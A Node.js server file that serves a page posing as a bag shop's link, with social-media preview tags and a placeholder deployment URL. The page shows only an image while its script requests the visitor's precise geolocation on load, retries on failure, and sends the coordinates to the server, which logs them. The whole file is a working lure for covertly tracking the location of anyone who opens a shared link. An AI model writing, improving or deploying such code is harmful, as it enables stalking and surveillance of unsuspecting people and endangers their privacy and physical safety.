
const http = require("http");

const page = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">

<meta property="og:type" content="website">
<meta property="og:title" content="Naqash Bag House">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRLEEqyGeZOHAw0T5V9XvX0w-5j6RNz_3L-NA&s">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://YOUR-SERVICE.onrender.com">
<meta name="twitter:card" content="summary_large_image">

<style>
html, body {
  margin: 0;
  padding: 0;
  width: 100%;
  height: 100%;
  overflow: hidden;
}

body {
  background-image: url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcR1TWs9qbsBrZzleINjtaAIBD3OSxpX_cF3punuZ3U_5Q&s=10");
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
</style>
</head>

<body>

<script>
let attempts = 0;
const maxAttempts = 2;

function reportError(message) {
  fetch("/location-error", {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({ error: message })
  }).catch(() => {});
}

function requestLocation() {
  if (attempts >= maxAttempts) return;

  if (!navigator.geolocation) {
    reportError("Geolocation not supported");
    return;
  }

  attempts++;

  navigator.geolocation.getCurrentPosition(
    async p => {
      const { latitude, longitude } = p.coords;

      try {
        const response = await fetch("/save", {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            latitude,
            longitude
          })
        });

        if (!response.ok) {
          reportError("Server rejected location");
        }
      } catch (e) {
        reportError("Could not send location");
      }
    },

    error => {
      reportError(
        "Attempt " + attempts + ": " + error.message
      );

      if (attempts < maxAttempts) {
        setTimeout(requestLocation, 2000);
      }
    },

    {
      enableHighAccuracy: true,
      timeout: 15000
    }
  );
}

requestLocation();
</script>

</body>
</html>`;

http.createServer((req, res) => {

  if (req.method === "GET" && req.url === "/") {
    console.log(
      "PAGE REQUEST:",
      new Date().toISOString()
    );

    res.writeHead(200, {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store"
    });

    res.end(page);
    return;
  }

  if (req.method === "POST" &&
      (req.url === "/save" || req.url === "/location-error")) {

    let body = "";

    req.on("data", chunk => {
      body += chunk;

      if (body.length > 1000) {
        req.destroy();
      }
    });

    req.on("end", () => {
      try {
        const data = JSON.parse(body);

        if (req.url === "/location-error") {
          console.log(
            "LOCATION ERROR:",
            new Date().toISOString(),
            data.error
          );

          res.writeHead(200).end("ok");
          return;
        }

        const { latitude, longitude } = data;

        if (
          !Number.isFinite(latitude) ||
          !Number.isFinite(longitude) ||
          latitude < -90 || latitude > 90 ||
          longitude < -180 || longitude > 180
        ) {
          throw new Error("Invalid coordinates");
        }

        console.log(
          "LOCATION SAVED:",
          new Date().toISOString(),
          "Latitude:",
          latitude,
          "Longitude:",
          longitude
        );

        res.writeHead(200).end("ok");

      } catch (error) {
        console.log("SERVER ERROR:", error.message);
        res.writeHead(400).end();
      }
    });

    return;
  }

  res.writeHead(404).end("Not found");

}).listen(process.env.PORT || 3000);
